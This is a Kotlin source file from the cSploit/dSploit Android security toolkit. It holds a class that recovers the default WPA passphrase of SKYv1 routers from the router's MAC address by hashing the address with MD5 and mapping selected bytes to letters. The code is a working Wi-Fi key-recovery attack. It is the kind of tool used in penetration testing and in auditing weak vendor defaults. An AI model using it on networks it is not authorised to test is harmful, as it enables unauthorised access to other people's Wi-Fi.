/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.wifi.algorithms

import org.csploit.android.wifi.Keygen
import java.nio.charset.Charset
import java.security.MessageDigest
import java.security.NoSuchAlgorithmException

/*
 * This is the algorithm to generate the WPA passphrase
 * for the SKYv1.
 * Generate the md5 hash form the mac.
 * Use the numbers in the following positions on the hash.
 *  Position 3,7,11,15,19,23,27,31 ,
 *  Use theses numbers, modulus 26, to find the correct letter
 *  and append to the key.
 */
class SkyV1Keygen(ssid: String, mac: String, level: Int, enc: String) :
    Keygen(ssid, mac, level, enc) {

    private var md: MessageDigest? = null

    override fun getKeys(): MutableList<String>? {
        if (getMacAddress().length != 12) {
            setErrorMessage("This key cannot be generated without MAC address.")
            return null
        }
        try {
            md = MessageDigest.getInstance("MD5")
        } catch (e1: NoSuchAlgorithmException) {
            setErrorMessage("This phone cannot process a MD5 hash.")
            return null
        }
        md!!.reset()
        md!!.update(getMacAddress().toByteArray(Charset.defaultCharset()))
        val hash: ByteArray = md!!.digest()
        var key: String = ""
        for (i in 1..15 step 2) {
            var index: Int = hash[i].toInt() and 0xFF
            index %= 26
            key += ALPHABET.substring(index, index + 1)
        }

        addPassword(key)
        return getResults()
    }

    companion object {
        private const val ALPHABET: String = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    }
}
